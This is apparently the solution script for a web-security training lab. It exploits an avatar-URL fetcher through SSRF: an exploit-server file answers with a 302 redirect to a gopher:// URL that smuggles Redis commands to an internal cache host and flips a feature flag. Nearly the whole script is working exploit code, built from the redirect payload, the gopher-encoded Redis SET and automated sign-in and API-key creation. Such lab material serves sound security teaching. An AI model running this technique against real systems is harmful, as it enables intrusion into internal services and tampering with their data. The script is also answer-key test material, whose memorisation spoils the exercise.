#!/usr/bin/env python3
"""REST-VH-03 solution: PUT /api/v2/me/avatar checks the scheme, checks and pins the first hop and wants an image,
but libcurl follows redirects to any protocol (CURLOPT_REDIR_PROTOCOLS_STR "all"). An exploit-server file answers
302 with a gopher:// Location that speaks Redis and turns on Larkspur's white-label flag.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password …

Standard library only. Exit 0 once the academy shows the lab solved; 1 when the patched build refuses."""
import argparse
import html
import http.cookiejar
import json
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "rest-vh-03-redirect-to-gopher"
CSRF = re.compile(r'name="csrf[-_]token"\s+(?:content|value)="([^"]+)"')


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                                  urllib.request.HTTPCookieProcessor(self.jar))

    def call(self, method: str, path: str, data=None, headers=None, timeout: float = 60):
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        hdrs = dict(headers or {})
        if isinstance(data, dict):
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        req = urllib.request.Request(self.base + path, data=body, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str = "/") -> str:
        for _attempt in range(5):
            m = CSRF.search(self.call("GET", path)[1])
            if m:
                return html.unescape(m.group(1))
            time.sleep(2)
        sys.exit(f"no CSRF token on {path}")


def sign_in(app: Client, user: str, password: str) -> str:
    token = app.csrf("/login")
    app.call("POST", "/login", {"username": user, "password": password, "csrf_token": token})
    csrf = app.csrf("/")
    _s, page = app.call("POST", "/settings/api-keys", {"name": "avatar sync", "csrf_token": csrf})
    m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        for key_id in re.findall(r'/settings/api-keys/(\d+)/revoke', app.call("GET", "/settings/api-keys")[1]):
            app.call("POST", f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
        _s, page = app.call("POST", "/settings/api-keys", {"name": "avatar sync", "csrf_token": csrf})
        m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        sys.exit("could not create an API key")
    return html.unescape(m.group(1)).strip()


def solved(academy: Client, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(1)
    return False


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Client(args.app), Client(args.academy)

    print("1. Sign in and create an API key")
    key = sign_in(app, args.user, args.password)
    api = {"Authorization": f"Bearer {key}", "Content-Type": "application/json", "Accept": "application/json"}

    print("2. The first hop is checked: an internal address is refused")
    status, text = app.call("PUT", "/api/v2/me/avatar", json.dumps({"source": {"url": "http://cache.nexalink.internal/"}}).encode(), api)
    print(f"   HTTP {status}: {text[:120]}")

    print("3. Exploit-server file that redirects to gopher://cache.nexalink.internal:6379 (SET the flag, QUIT)")
    redis = "SET nexalink.flags.larkspur.white_label 1\r\nQUIT\r\n"
    location = "gopher://cache.nexalink.internal:6379/_" + urllib.parse.quote(redis, safe="")
    path = f"/avatar-{secrets.token_hex(4)}.png"
    academy.call("POST", "/exploit/files", {"path": path, "status": "302", "headers": f"Location: {location}",
                                            "body": "", "csrf_token": academy.csrf("/exploit")})
    print(f"   http://exploit.oast.test{path} -> {location}")

    print("4. PUT /api/v2/me/avatar with the exploit-server URL")
    status, text = app.call("PUT", "/api/v2/me/avatar",
                            json.dumps({"source": {"url": f"http://exploit.oast.test{path}"}}).encode(), api)
    print(f"   HTTP {status}: {text[:160]}")
    if "We couldn't fetch that URL" in text:
        print("blocked: the patched build refused the redirect")
        return 1

    print("5. Wait for the academy to record the solve")
    if solved(academy):
        print("solved: Larkspur's white-label flag is on")
        return 0
    print("not solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
